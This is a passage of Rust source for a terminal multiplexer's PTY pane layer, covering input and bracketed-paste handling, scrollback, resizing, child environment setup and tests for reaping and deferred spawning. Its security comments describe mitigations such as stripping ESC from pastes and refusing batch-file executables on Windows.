    pub(crate) fn mark_data_pending_for_test(&self) {
        self.data_pending.store(true, Ordering::Release);
    }

    /// Clear the pending-output coalescing flag so the reader's next
    /// announcement fires immediately. Input is interaction, not background
    /// output, and a parked `wait.output` must stay event-driven (docs/81).
    pub fn rearm_pty_notify(&self) {
        self.data_pending
            .store(false, std::sync::atomic::Ordering::Release);
    }

    /// Detach this pane's output-coalescing flag from the live reader so a
    /// test can observe `send` clearing it without a shell-output race.
    #[cfg(test)]
    pub(crate) fn isolate_output_pending_for_test(&mut self) {
        self.data_pending = Arc::new(AtomicBool::new(false));
    }

    pub fn send(&self, bytes: &[u8]) {
        self.rearm_pty_notify();
        let _ = self.input_tx.send(InputAction::Bytes(bytes.to_vec()));
    }

    /// Enqueue input and report a closed PTY writer instead of silently
    /// treating it as delivery. Review-note handoff uses this before recording
    /// delivery metadata; ordinary interactive input keeps the infallible API.
    pub fn try_send(&self, bytes: &[u8]) -> Result<(), String> {
        self.rearm_pty_notify();
        self.input_tx
            .send(InputAction::Bytes(bytes.to_vec()))
            .map_err(str::to_string)
    }

    pub(crate) fn acknowledge_input_rejection(&self) {
        self.input_tx.acknowledge_rejection();
    }

    #[cfg(test)]
    pub(crate) fn replace_input_sender_for_test(&mut self, sender: Sender<InputAction>) {
        self.input_tx = sender.into();
    }

    /// Enqueue one atomic submitted-text action for protocol consumers. Queue
    /// success is dispatch evidence only; it does not claim the child consumed
    /// or acted on the bytes.
    pub fn try_submit_text(&self, text: &str) -> Result<(), String> {
        self.try_submit_text_with_settle(text, std::time::Duration::from_millis(30))
    }

    /// Admit paste and Enter together, preserving the caller's settle policy.
    pub(crate) fn try_submit_text_with_settle(
        &self,
        text: &str,
        settle: std::time::Duration,
    ) -> Result<(), String> {
        let bracketed = self
            .engine
            .lock()
            .map(|engine| engine.bracketed_paste())
            .unwrap_or(false);
        self.rearm_pty_notify();
        self.input_tx
            .send(InputAction::Submit {
                paste: if text.is_empty() {
                    Vec::new()
                } else {
                    wrap_paste(text, bracketed)
                },
                settle,
            })
            .map_err(str::to_string)
    }

    pub fn terminal_runtime(&self) -> Option<TerminalRuntime> {
        self.terminal_runtime
            .lock()
            .ok()
            .and_then(|runtime| runtime.clone())
    }

    pub fn content_revision(&self) -> u64 {
        self.content_revision.load(Ordering::Acquire)
    }

    /// Record that the captured text changed without new child output, as
    /// after a reflow, so revision-driven readers take a fresh capture.
    pub fn note_reflow(&self) {
        self.content_revision.fetch_add(1, Ordering::Release);
    }

    pub fn content_revision_handle(&self) -> Arc<AtomicU64> {
        self.content_revision.clone()
    }

    pub fn child_exited(&self) -> bool {
        self.child_exited.load(Ordering::SeqCst)
    }

    fn wake_history_maintenance(&self) {
        self.input_tx.wake();
        #[cfg(windows)]
        self.history_maintenance_pending
            .store(true, Ordering::Release);
    }

    /// Apply a new per-pane history memory budget, shrinking retention immediately.
    pub fn set_history_budget(&self, bytes: usize) {
        if let Ok(mut e) = self.engine.lock() {
            e.set_history_budget(bytes);
        }
        self.wake_history_maintenance();
    }

    /// Scroll this pane's scrollback viewport `delta` lines (positive = up into
    /// history). No-op on the alternate screen (the running app owns scrolling).
    pub fn scroll(&self, delta: i32) {
        if let Ok(mut e) = self.engine.lock() {
            e.scroll(delta);
        }
    }

    /// Jump the viewport to the top of retained scrollback.
    pub fn scroll_to_top(&self) {
        if let Ok(mut e) = self.engine.lock() {
            e.scroll_to_top();
        }
    }

    /// Snap the viewport back to the live bottom.
    pub fn scroll_to_bottom(&self) {
        if let Ok(mut e) = self.engine.lock() {
            e.scroll_to_bottom();
        }
    }

    /// Number of retained rows, including the visible screen.
    pub fn retained_row_count(&self) -> usize {
        self.engine
            .lock()
            .map(|e| e.retained_row_count())
            .unwrap_or(0)
    }

    /// `(visible_top, retained_rows)` from one terminal snapshot. Mouse
    /// selection uses this to bind a screen row to retained history without an
    /// output burst changing the history length between separate reads.
    pub(crate) fn retained_viewport(&self) -> Option<(usize, usize)> {
        self.engine.lock().ok().map(|engine| {
            (
                engine.history_len().saturating_sub(engine.scroll_offset()),
                engine.retained_row_count(),
            )
        })
    }

    /// Read one retained row without allocating every other row.
    #[cfg(test)]
    pub fn retained_row_text(&self, index: usize) -> Option<String> {
        self.engine.lock().ok()?.retained_row_text(index)
    }

    /// Visit retained rows under one engine lock. Each callback receives the
    /// row index, history length, total row count, and text from one consistent
    /// terminal snapshot.
    pub fn for_each_retained_row(&self, f: &mut dyn FnMut(usize, usize, usize, &str)) {
        self.try_for_each_retained_row(&mut |index, history, row_count, line| {
            f(index, history, row_count, line);
            std::ops::ControlFlow::Continue(())
        });
    }

    /// Visit retained rows under one engine lock and stop before formatting the
    /// next row when the callback breaks.
    pub fn try_for_each_retained_row(
        &self,
        f: &mut dyn FnMut(usize, usize, usize, &str) -> std::ops::ControlFlow<()>,
    ) {
        if let Ok(engine) = self.engine.lock() {
            let history = engine.history_len();
            let row_count = engine.retained_row_count();
            engine.try_for_each_retained_row(&mut |index, line| f(index, history, row_count, line));
        }
    }

    /// Extract retained terminal text by grid cell rather than string index.
    /// This keeps wide glyphs and combining sequences aligned with selection
    /// highlights.
    pub fn retained_selection_text(
        &self,
        range: ((usize, usize), (usize, usize)),
    ) -> Option<String> {
        self.engine.lock().ok()?.retained_selection_text(range)
    }

    /// Extract a selection expressed in the currently visible viewport. This
    /// is the fallback when a mouse press could not snapshot retained-history
    /// coordinates, and still preserves terminal cell semantics for Unicode.
    pub fn visible_selection_text(
        &self,
        ((start_row, start_col), (end_row, end_col)): ((usize, usize), (usize, usize)),
    ) -> Option<String> {
        let engine = self.engine.lock().ok()?;
        let visible_top = engine.history_len().saturating_sub(engine.scroll_offset());
        let row_count = engine.retained_row_count();
        let last_row = row_count.checked_sub(1)?;
        engine.retained_selection_text((
            (
                visible_top.saturating_add(start_row).min(last_row),
                start_col,
            ),
            (visible_top.saturating_add(end_row).min(last_row), end_col),
        ))
    }

    /// Cell geometry used by keyboard copy-mode navigation.
    pub fn retained_row_layout(
        &self,
        index: usize,
    ) -> Option<crate::terminal::vt::RetainedRowLayout> {
        self.engine.lock().ok()?.retained_row_layout(index)
    }

    /// Jump the scrollback viewport so the row `offset` lines above the live
    /// bottom is at the top, to land on a search match (docs/63).
    pub fn scroll_to(&self, offset: usize) {
        if let Ok(mut e) = self.engine.lock() {
            e.scroll_to(offset);
        }
    }

    /// `(offset, history_len)` — the current scroll position and the total
    /// scrollback, read together under one lock (for scroll mode's `1`–`9` jump).
    pub fn scroll_state(&self) -> (usize, usize) {
        self.engine
            .lock()
            .map(|e| (e.scroll_offset(), e.history_len()))
            .unwrap_or((0, 0))
    }

    /// Read-only accounting for retained terminal history.
    pub fn history_metrics(&self) -> crate::terminal::vt::HistoryMetrics {
        self.engine.lock().map(|e| e.history_metrics()).unwrap_or(
            crate::terminal::vt::HistoryMetrics {
                offset: 0,
                retained_rows: 0,
                budget_bytes: 0,
                retained_bytes: 0,
                estimated_grid_bytes: 0,
                cache_bytes: None,
                compacted_rows: None,
                allocated_cells: None,
                packed_blocks: None,
                packed_bytes: None,
                packed_rows: None,
                dense_row_bytes: None,
                row_descriptor_bytes: None,
                allocation_count: None,
                exact_bytes: false,
            },
        )
    }

    /// Whether the child is on the alternate screen — callers forward wheel
    /// input to the app there instead of scrolling scrollback.
    pub fn alt_screen(&self) -> bool {
        self.engine.lock().map(|e| e.alt_screen()).unwrap_or(false)
    }

    /// Input modes read together under one engine lock.
    pub fn key_encoding_modes(&self) -> KeyEncodingModes {
        self.engine
            .lock()
            .map(|e| KeyEncodingModes::from_engine(&*e))
            .unwrap_or_default()
    }

    /// `(mouse_report, sgr)` — whether the child tracks the mouse, and whether
    /// it wants SGR-encoded reports. Read together under one lock.
    /// The app's mouse-tracking state, read under **one** engine lock — callers
    /// cache what they need (e.g. for the length of a drag) rather than re-lock
    /// per event, since the PTY reader holds this mutex during output bursts.
    pub fn mouse_mode(&self) -> MouseModes {
        self.engine
            .lock()
            .map(|e| MouseModes {
                report: e.mouse_report(),
                drag: e.mouse_drag(),
                motion: e.mouse_motion(),
                sgr: e.sgr_mouse(),
                alternate_scroll: e.alternate_scroll(),
            })
            .unwrap_or_default()
    }

    /// Whether plain page keys should scroll Luvus's host history. Full-screen
    /// programs, mouse-tracking TUIs, and primary-screen pagers in application
    /// cursor mode retain their own key handling.
    pub fn host_page_keys(&self) -> bool {
        self.engine
            .lock()
            .map(|e| !e.alt_screen() && !e.mouse_report() && !e.application_cursor())
            .unwrap_or(false)
    }

    /// Send pasted text to the child, wrapped in the bracketed-paste markers
    /// when the child asked for them (DECSET 2004).
    ///
    /// The outer terminal hands luvus a paste with its markers already stripped
    /// (crossterm turns `ESC[200~ … ESC[201~` into one `Event::Paste`), so
    /// forwarding the bare text would make the child see it as ordinary typing.
    /// Programs that distinguish the two then misbehave: an agent CLI shows a
    /// dropped file's path as literal text instead of attaching the file, and
    /// vim auto-indents pasted code. Re-wrapping restores the distinction.
    pub fn send_paste(&self, text: &str) {
        let _ = self.try_send_paste(text);
    }

    pub fn try_send_paste(&self, text: &str) -> Result<(), String> {
        let bracketed = self
            .engine
            .lock()
            .map(|engine| engine.bracketed_paste())
            .unwrap_or(false);
        self.try_send(&wrap_paste(text, bracketed))
    }

    /// Resize the PTY + engine. Returns whether the size actually changed (so the
    /// caller can note the resize for detection's post-resize grace, docs/07).
    /// A deferred pane that has not spawned yet records the size; the spawn
    /// worker applies it (docs/82).
    pub fn resize(&mut self, cols: u16, rows: u16) -> bool {
        if cols == 0 || rows == 0 {
            return false;
        }
        {
            let mut size = self.size.lock().unwrap_or_else(|p| p.into_inner());
            if (cols, rows) == *size {
                return false;
            }
            *size = (cols, rows);
        }
        if let Ok(master) = self.master.lock() {
            if let Some(master) = master.as_ref() {
                let _ = master.resize(PtySize {
                    rows,
                    cols,
                    pixel_width: 0,
                    pixel_height: 0,
                });
            }
        }
        if let Ok(mut e) = self.engine.lock() {
            e.resize(cols, rows);
        }
        self.wake_history_maintenance();
        crate::logging::event(
            crate::logging::EventKind::PtyResize,
            &[
                crate::logging::Field::PaneId(u64::from(self.id.0)),
                crate::logging::Field::Cols(u64::from(cols)),
                crate::logging::Field::Rows(u64::from(rows)),
            ],
        );
        true
    }

    #[cfg(test)]
    pub(crate) fn size(&self) -> (u16, u16) {
        *self.size.lock().unwrap_or_else(|p| p.into_inner())
    }
}

/// Pasted text as the bytes to write to the child: wrapped in the
/// bracketed-paste markers when `bracketed`, bare otherwise.
///
/// Inside the markers, every ESC is dropped. Text copied from a web page can
/// hide its own end marker followed by a command, and the shell would run that
/// command the moment it arrived instead of waiting for Enter. Without ESC no
/// end marker can appear early. Other terminals strip ESC the same way.
fn wrap_paste(text: &str, bracketed: bool) -> Vec<u8> {
    if !bracketed {
        return text.as_bytes().to_vec();
    }
    let mut out = Vec::with_capacity(text.len() + 12);
    out.extend_from_slice(b"\x1b[200~");
    out.extend(text.bytes().filter(|byte| *byte != 0x1b));
    out.extend_from_slice(b"\x1b[201~");
    out
}

/// The executable a direct resume may start on Windows, as an absolute path.
///
/// `CreateProcessW` runs a `.bat` or `.cmd` file through cmd.exe, which reads
/// `&` and `|` in its arguments as syntax, and looks for an unresolved name in
/// the server's own directory. Accept only an `.exe` or `.com` file from an
/// absolute location; `None` leaves the pane to the normal shell restore.
#[cfg(any(windows, test))]
fn direct_executable(
    program: &str,
    path: &std::ffi::OsStr,
    pathext: &std::ffi::OsStr,
) -> Option<PathBuf> {
    let native = |file: &std::path::Path| {
        file.extension()
            .is_some_and(|ext| ext.eq_ignore_ascii_case("exe") || ext.eq_ignore_ascii_case("com"))
    };
    let find = |file: PathBuf| {
        if native(&file) && file.is_file() {
            return Some(file);
        }
        std::env::split_paths(pathext).find_map(|ext| {
            let mut name = file.clone().into_os_string();
            name.push(ext);
            Some(PathBuf::from(name)).filter(|candidate| candidate.is_file())
        })
    };
    let program = std::path::Path::new(program);
    let found = if program.is_absolute() {
        find(program.to_path_buf())
    } else {
        std::env::split_paths(path)
            .filter(|dir| dir.is_absolute())
            .find_map(|dir| find(dir.join(program)))
    };
    // The first match is the one a shell would run, so a batch shim that
    // shadows an executable is refused rather than skipped.
    found.filter(|file| native(file))
}

fn command_from_argv(argv: &[String]) -> Option<(CommandBuilder, String)> {
    let (program, args) = argv.split_first()?;
    if program.is_empty() {
        return None;
    }
    let mut command = CommandBuilder::new(program);
    for arg in args {
        command.arg(arg);
    }
    Some((command, basename(program)))
}

/// The file-name component of a program path, for the pane's display command.
fn basename(s: &str) -> String {
    std::path::Path::new(s)
        .file_name()
        .and_then(|n| n.to_str())
        .unwrap_or(s)
        .to_string()
}

/// Apply the working directory and identity environment every pane child
/// inherits — shared by the synchronous and deferred spawn paths so a pane
/// always gets the same contract regardless of when its shell starts.
fn apply_pane_env(
    cmd: &mut CommandBuilder,
    id: PaneId,
    cwd: &std::path::Path,
    extra_env: &[(String, String)],
    resume_token: Option<&str>,
    images: bool,
) {
    cmd.cwd(cwd);
    // Caller-supplied env first, then luvus's identity vars (so they can't
    // be overridden — no spoofing the module/pane identity).
    for (k, v) in extra_env {
        cmd.env(k, v);
    }
    // A persistent Luvus server may have been started through an SSH bridge.
    // Its panes own fresh local PTYs, so inheriting the bridge's connection
    // identity makes terminal applications misclassify those PTYs as SSH
    // terminals long after the originating connection is gone. Keep
    // SSH_AUTH_SOCK: forwarded agent access is still useful inside panes.
    for key in ["SSH_CONNECTION", "SSH_CLIENT", "SSH_TTY"] {
        cmd.env_remove(key);
    }
    cmd.env("TERM", "xterm-256color");
    if images {
        for (key, value) in crate::agent::registry::TERMINAL_IMAGE_ENV {
            // `get_env` also sees the inherited value: the user's choice wins.
            if cmd.get_env(key).is_none() {
                cmd.env(key, value);
            }
        }
    }
    // A nested Luvus must not inherit another pane's resume token. Each PTY
    // gets a fresh value, and only while program resume is enabled.
    cmd.env_remove("OSC7577_TOKEN");
    if let Some(token) = resume_token.filter(|_| crate::terminal::program_resume::enabled()) {
        cmd.env("OSC7577_TOKEN", token);
    }
    cmd.env("LUVUS_ENV", "1");
    cmd.env("LUVUS_PANE_ID", id.0.to_string());
    if let Some(sock) = crate::ipc::api::socket_path_env() {
        cmd.env("LUVUS_SOCKET_PATH", &sock);
    }
    if let Some(address) = crate::ipc::api::socket_address_env() {
        cmd.env("LUVUS_API_ADDRESS", &address);
    }
    if let Some(name) = crate::session::active_name() {
        cmd.env(crate::session::SESSION_ENV_VAR, &name);
    }
    // This session's exact binary, so an agent can use `$LUVUS_BIN_PATH`
    // instead of a `luvus` on PATH that may be an older install with a
    // different CLI (skill/binary skew). Matches the server it talks to.
    if let Ok(exe) = std::env::current_exe() {
        cmd.env("LUVUS_BIN_PATH", &exe);
        if let Some(path) = path_with_server_binary(&exe, std::env::var_os("PATH")) {
            cmd.env("PATH", path);
        }
    }
}

/// Put the server's own executable directory first without dropping the
/// user's existing command search path. A debug server therefore gives its
/// panes the debug CLI, while an installed server gives them that exact
/// release CLI. `split_paths`/`join_paths` keep this portable across Unix and
/// Windows and avoid shell-specific quoting.
fn path_with_server_binary(exe: &Path, inherited: Option<OsString>) -> Option<OsString> {
    let binary_dir = exe.parent()?;
    let mut entries = vec![binary_dir.to_path_buf()];
    if let Some(inherited) = inherited {
        entries.extend(
            std::env::split_paths(&inherited).filter(|entry| entry.as_path() != binary_dir),
        );
    }
    std::env::join_paths(entries).ok()
}

#[cfg(windows)]
#[allow(clippy::too_many_arguments)]
fn read_loop(
    id: PaneId,
    mut reader: Box<dyn Read + Send>,
    engine: Arc<Mutex<dyn VtEngine>>,
    tx: Sender<AppEvent>,
    data_pending: Arc<AtomicBool>,
    resume_pending: Arc<AtomicBool>,
    content_revision: Arc<AtomicU64>,
    resume: Arc<Mutex<crate::terminal::program_resume::ProgramResume>>,
) {
    let output_timer = Arc::new(AtomicBool::new(false));
    let mut buf = [0u8; PTY_READ_BUFFER_BYTES];
    loop {
        match reader.read(&mut buf) {
            Ok(0) | Err(_) => {
                output_timer.store(false, Ordering::Release);
                let expired = engine.lock().is_ok_and(|mut terminal| {
                    let Some(deadline) = terminal.output_deadline() else {
                        return false;
                    };
                    terminal.expire_output(deadline)
                });
                if expired {
                    content_revision.fetch_add(1, Ordering::Release);
                    let _ = tx.send(AppEvent::PtyData(id));
                }
                let _ = tx.send(AppEvent::PtyIoClosed(id));
                break;
            }
            Ok(n) => {
                if let Ok(mut e) = engine.lock() {
                    e.advance(&buf[..n]);
                    content_revision.fetch_add(1, Ordering::Release);
                }
                arm_output_timer(id, &engine, &tx, &content_revision, &output_timer);
                let resume_wake = crate::terminal::program_resume::ingest_and_arm(
                    &resume,
                    &resume_pending,
                    &buf[..n],
                );
                // Announce new output only when no announcement is already in
                // flight — the loop reads the engine's *latest* state anyway,
                // so a burst needs one wakeup, not one per read. A resume
                // report still wakes when output coalescing is already armed.
                let data_wake = !data_pending.swap(true, Ordering::AcqRel);
                if (data_wake || resume_wake) && tx.send(AppEvent::PtyData(id)).is_err() {
                    break;
                }
            }
        }
    }
}

#[cfg(windows)]
fn arm_output_timer(
    id: PaneId,
    engine: &Arc<Mutex<dyn VtEngine>>,
    tx: &Sender<AppEvent>,
    content_revision: &Arc<AtomicU64>,
    armed: &Arc<AtomicBool>,
) {
    // Check and claim under the engine lock. The timer gives up ownership
    // under the same lock, so a hold that starts as it exits still gets a timer.
    {
        let Ok(terminal) = engine.lock() else {
            return;
        };
        if terminal.output_deadline().is_none() || armed.swap(true, Ordering::AcqRel) {
            return;
        }
    }
    let engine = Arc::clone(engine);
    let tx = tx.clone();
    let content_revision = Arc::clone(content_revision);
    let armed = Arc::clone(armed);
    thread::spawn(move || loop {
        if !armed.load(Ordering::Acquire) {
            return;
        }
        let deadline = {
            let terminal = engine.lock().ok();
            let deadline = terminal
                .as_ref()
                .and_then(|terminal| terminal.output_deadline());
            if deadline.is_none() {
                armed.store(false, Ordering::Release);
            }
            deadline
        };
        let Some(deadline) = deadline else {
            return;
        };
        let now = std::time::Instant::now();
        if deadline > now {
            thread::sleep(deadline.duration_since(now));
            continue;
        }
        // Expire against the clock. Output may have refreshed the deadline
        // since the check above, and that newer hold must keep waiting.
        let expired = engine
            .lock()
            .is_ok_and(|mut terminal| terminal.expire_output(std::time::Instant::now()));
        if expired {
            content_revision.fetch_add(1, Ordering::Release);
            let _ = tx.send(AppEvent::PtyData(id));
        }
        // Keep this one timer owner while checking for a deadline refreshed by
        // output racing the expiry. This avoids recursive timer threads and
        // leaves the armed bit set until the final deadline is consumed.
    });
}

#[cfg(all(test, unix))]
mod reap_tests {
    use super::*;
    use crate::ids::PaneId;

    struct SignalMaskGuard(libc::sigset_t);

    impl SignalMaskGuard {
        fn block_sigchld() -> Self {
            unsafe {
                let mut sigchld: libc::sigset_t = std::mem::zeroed();
                libc::sigemptyset(&mut sigchld);
                libc::sigaddset(&mut sigchld, libc::SIGCHLD);
                let mut previous: libc::sigset_t = std::mem::zeroed();
                let result = libc::pthread_sigmask(libc::SIG_BLOCK, &sigchld, &mut previous);
                assert_eq!(
                    result,
                    0,
                    "block SIGCHLD: {}",
                    std::io::Error::from_raw_os_error(result)
                );
                Self(previous)
            }
        }
    }

    impl Drop for SignalMaskGuard {
        fn drop(&mut self) {
            unsafe {
                let _ = libc::pthread_sigmask(libc::SIG_SETMASK, &self.0, std::ptr::null_mut());
            }
        }
    }

    fn alive(pid: u32) -> bool {
        unsafe { libc::kill(pid as libc::pid_t, 0) == 0 }
    }

    fn wait_gone(pid: u32) -> bool {
        for _ in 0..40 {
            if !alive(pid) {
                return true;
            }
            std::thread::sleep(std::time::Duration::from_millis(50));
        }
        false
    }

    fn spawn_sh() -> Pane {
        let (tx, rx) = mpsc::channel();
        std::mem::forget(rx); // the real app holds the receiver for the session
        Pane::spawn(
            PaneId::alloc(),
            80,
            24,
            std::env::temp_dir(),
            tx,
            None,
            "/bin/sh",
            500,
            PaneAppearance::default(),
            &GraphicsRuntime::for_tests(),
        )
        .expect("spawn")
    }

    #[test]
    fn panes_share_one_child_reaper_thread() {
        let first = spawn_sh();
        let second = spawn_sh();
        assert_eq!(CHILD_REAPER_STARTS.load(Ordering::SeqCst), 1);
        drop(first);
        drop(second);
    }
    #[test]
    fn inherited_blocked_sigchld_still_reaps_natural_exit() {
        const CHILD_RUN: &str = "LUVUS_BLOCKED_SIGCHLD_REAPER_TEST";
        if std::env::var_os(CHILD_RUN).is_none() {
            // Run this case alone in a fresh process so SIGCHLD is blocked
            // before the process-wide OnceLock and handler are first touched.
            // The child's process-global handler disappears with the child, so
            // parallel tests cannot observe a temporary action.
            let output = std::process::Command::new(std::env::current_exe().expect("test binary"))
                .args([
                    "--exact",
                    "terminal::pty::reap_tests::inherited_blocked_sigchld_still_reaps_natural_exit",
                    "--nocapture",
                ])
                .env(CHILD_RUN, "1")
                .output()
                .expect("run isolated blocked-SIGCHLD test");
            assert!(
                output.status.success(),
                "isolated blocked-SIGCHLD test failed:\nstdout:\n{}\nstderr:\n{}",
                String::from_utf8_lossy(&output.stdout),
                String::from_utf8_lossy(&output.stderr)
            );
            return;
        }

        let _mask = SignalMaskGuard::block_sigchld();
        assert_eq!(
            CHILD_REAPER_STARTS.load(Ordering::SeqCst),
            0,
            "the isolated process must block SIGCHLD before reaper setup"
        );

        let (tx, rx) = mpsc::channel();
        let id = PaneId::alloc();
        let pane = Pane::spawn(
            id,
            80,
            24,
            std::env::temp_dir(),
            tx,
            None,
            "/bin/sh",
            500,
            PaneAppearance::default(),
            &GraphicsRuntime::for_tests(),
        )
        .expect("spawn shell with inherited blocked SIGCHLD");
        let pid = pane.child_pid.load(Ordering::SeqCst);
        assert_ne!(pid, 0);

        // Let the reaper reach its infinite poll before the child exits. With
        // SIGCHLD inherited as blocked, the old design stranded here forever.
        std::thread::sleep(std::time::Duration::from_millis(200));
        pane.send(b"exit\r");

        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(5);
        while !pane.child_exited.load(Ordering::SeqCst) {
            let remaining = deadline.saturating_duration_since(std::time::Instant::now());
            assert!(
                !remaining.is_zero(),
                "natural child exit never woke the reaper"
            );
            // The PTY actor may publish PtyIoClosed before the child waiter. Keep
            // waiting until the reaper sets child_exited, which is the behavior
            // this blocked-signal regression is proving.
            match rx.recv_timeout(remaining.min(std::time::Duration::from_millis(50))) {
                Ok(AppEvent::PtyIoClosed(exited) | AppEvent::PtyReaped(exited, _))
                    if exited == id => {}
                Ok(_) | Err(mpsc::RecvTimeoutError::Timeout) => {}
                Err(error) => panic!("natural child exit never woke the reaper: {error}"),
            }
        }
        assert!(wait_gone(pid), "naturally exited child was not reaped");
        drop(pane);
    }

    #[test]
    fn dropping_a_live_child_is_still_reaped() {
        let pane = spawn_sh();
        let pid = pane.child_pid.load(Ordering::SeqCst);
        assert_ne!(pid, 0);
        assert!(alive(pid));
        std::thread::sleep(std::time::Duration::from_millis(50));
        drop(pane);
        assert!(wait_gone(pid), "exit is still reaped without a timer");
    }

    #[test]
    fn quiet_pty_sync_timeout_commits_and_announces_without_more_output() {
        let _env = crate::persist::test_env("pty-sync-timeout");
        let (tx, rx) = mpsc::channel();
        let pane = Pane::spawn_command(
            PaneId::alloc(),
            20,
            5,
            std::env::current_dir().unwrap(),
            tx,
            &[
                "/bin/sh".into(),
                "-c".into(),
                "printf '\\033[?2026hQUIET-SYNC'; sleep 10".into(),
            ],
            &[],
            64 * 1024,
            PaneAppearance::default(),
            &GraphicsRuntime::for_tests(),
        )
        .unwrap();
        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(3);
        let mut notified = false;
        loop {
            let remaining = deadline.saturating_duration_since(std::time::Instant::now());
            assert!(
                !remaining.is_zero(),
                "one-shot output deadline must wake a quiet PTY"
            );
            if let Ok(AppEvent::PtyData(_)) = rx.recv_timeout(remaining) {
                pane.take_data_pending();
                notified = true;
            }
            if pane
                .engine
                .lock()
                .unwrap()
                .screen_rows()
                .join("")
                .contains("QUIET-SYNC")
            {
                assert!(notified);
                break;
            }
        }
        assert!(pane.engine.lock().unwrap().output_deadline().is_none());
    }

    #[test]
    fn quiet_pty_history_and_resize_finish_incremental_maintenance() {
        let _env = crate::persist::test_env("pty-history-maintenance");
        let (tx, rx) = mpsc::channel();
        let mut pane = Pane::spawn_command(
            PaneId::alloc(), 80, 24, std::env::current_dir().unwrap(), tx,
            &["/bin/sh".into(), "-c".into(), "i=0; while [ $i -lt 2024 ]; do printf 'row %s cafe\n' \"$i\"; i=$((i + 1)); done; sleep 10".into()],
            &[], 16 * 1024 * 1024, PaneAppearance::default(), &GraphicsRuntime::for_tests(),
        ).unwrap();
        for resize in [false, true] {
            if resize {
                assert!(pane.resize(90, 24));
            }
            let deadline = std::time::Instant::now() + std::time::Duration::from_secs(5);
            loop {
                let complete = {
                    let engine = pane.engine.lock().unwrap();
                    let metrics = engine.history_metrics();
                    metrics.retained_rows >= 1900
                        && metrics.packed_rows.unwrap_or(0) > 1700
                        && !engine.history_maintenance_pending()
                };
                if complete {
                    break;
                }
                assert!(
                    std::time::Instant::now() < deadline,
                    "quiet packing must finish without another output event"
                );
                let _ = rx.recv_timeout(std::time::Duration::from_millis(10));
            }
        }
    }

    /// A deferred pane (docs/82) is fully usable before its shell exists:
    /// input queued right after creation reaches the child once the worker
    /// forks, and the pid stays 0 until then.
    #[test]
    fn deferred_pane_delivers_input_and_spawns_its_child() {
        // Keep the receiver alive: the reader thread exits when its PtyData
        // send fails, which would stop the pump after the first burst.
        let (tx, _rx) = mpsc::channel();
        let pane = Pane::spawn_deferred(
            PaneId::alloc(),
            80,
            24,
            std::env::temp_dir(),
            &[],
            tx,
            "/bin/sh",
            500,
            PaneAppearance::default(),
            &GraphicsRuntime::for_tests(),
        );
        assert_eq!(
            pane.child_pid.load(Ordering::SeqCst),
            0,
            "the child is forked off-loop, not at construction"
        );
        // Input sent before the fork must still arrive (queued writer).
        pane.send(b"echo DEFERRED-OK\r");
        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(10);
        loop {
            if pane
                .engine
                .lock()
                .unwrap()
                .detection_text(24)
                .contains("DEFERRED-OK")
            {
                break;
            }
            assert!(
                std::time::Instant::now() < deadline,
                "the deferred pane never delivered its input"
            );
            std::thread::sleep(std::time::Duration::from_millis(20));
        }
        assert_ne!(
            pane.child_pid.load(Ordering::SeqCst),
            0,
            "the worker forked the child"
        );
    }

    #[test]
    fn restored_deferred_pane_replays_saved_screen_immediately() {
        let (tx, _rx) = mpsc::channel();
        let pane = Pane::spawn_restored(
            PaneId::alloc(),
            80,
            24,
            std::env::temp_dir(),
            &[],
            tx,
            Some("RESTORED-SCREEN\r\n"),
            "/bin/sh",
            500,
            PaneAppearance::default(),
            &GraphicsRuntime::for_tests(),
        );
        assert!(
            pane.engine
                .lock()
                .unwrap()
                .detection_text(24)
                .contains("RESTORED-SCREEN"),
            "saved content is visible without waiting for the PTY worker"
        );
    }

    #[test]
    fn restored_deferred_pane_retries_a_fallback_cwd() {
        let (tx, rx) = mpsc::channel();
        let id = PaneId::alloc();
        let fallback = std::env::temp_dir();
        let missing = fallback.join(format!("luvus-missing-cwd-{}", std::process::id()));
        let pane = Pane::spawn_restored(
            id,
            80,
            24,
            missing,
            std::slice::from_ref(&fallback),
            tx,
            None,
            "/bin/sh",
            500,
            PaneAppearance::default(),
            &GraphicsRuntime::for_tests(),
        );

        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(10);
        loop {
            let remaining = deadline.saturating_duration_since(std::time::Instant::now());
            assert!(!remaining.is_zero(), "the fallback PTY never became ready");
            match rx.recv_timeout(remaining) {
                Ok(AppEvent::PtyReady { id: ready, cwd, .. }) if ready == id => {
                    assert_eq!(cwd, fallback);
                    break;
                }
                Ok(AppEvent::PtyExit(exited)) if exited == id => {
                    panic!("the restored pane closed instead of using its fallback cwd")
                }
                Ok(_) => {}
                Err(error) => panic!("the fallback PTY never became ready: {error}"),
            }
        }
        assert_ne!(pane.child_pid.load(Ordering::SeqCst), 0);
    }

    /// A deferred pane (the split path) whose primary cwd was deleted after it
    /// was resolved must retry its fallback chain rather than dying. Regression
    /// for the split that silently disappeared when its cwd vanished in the race
    /// window before the fork: same shape as the restore-path test above, but
    /// driven through `spawn_deferred`.
    #[test]
    fn deferred_pane_retries_a_fallback_cwd() {
        let (tx, rx) = mpsc::channel();
        let id = PaneId::alloc();
        let fallback = std::env::temp_dir();
        let missing = fallback.join(format!("luvus-missing-cwd-{}", std::process::id()));
        let pane = Pane::spawn_deferred(
            id,
            80,
            24,
            missing,
            std::slice::from_ref(&fallback),
            tx,
            "/bin/sh",
            500,
            PaneAppearance::default(),
            &GraphicsRuntime::for_tests(),
        );

        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(10);
        loop {
            let remaining = deadline.saturating_duration_since(std::time::Instant::now());
            assert!(!remaining.is_zero(), "the fallback PTY never became ready");
            match rx.recv_timeout(remaining) {
                Ok(AppEvent::PtyReady { id: ready, cwd, .. }) if ready == id => {
                    assert_eq!(cwd, fallback);
                    break;
                }
                Ok(AppEvent::PtyExit(exited)) if exited == id => {
                    panic!("the deferred pane closed instead of using its fallback cwd")
                }
                Ok(_) => {}
                Err(error) => panic!("the fallback PTY never became ready: {error}"),
            }
        }
        assert_ne!(pane.child_pid.load(Ordering::SeqCst), 0);
    }

    /// A resize issued before the deferred fork must still reach the child:
    /// the worker opens the PTY at the latest recorded size (docs/82).
    #[test]
    fn deferred_pane_applies_a_resize_racing_the_spawn() {
        let (tx, _rx) = mpsc::channel();
        let mut pane = Pane::spawn_deferred(
            PaneId::alloc(),
            80,
            24,
            std::env::temp_dir(),
            &[],
            tx,
            "/bin/sh",
            500,
            PaneAppearance::default(),
            &GraphicsRuntime::for_tests(),
        );
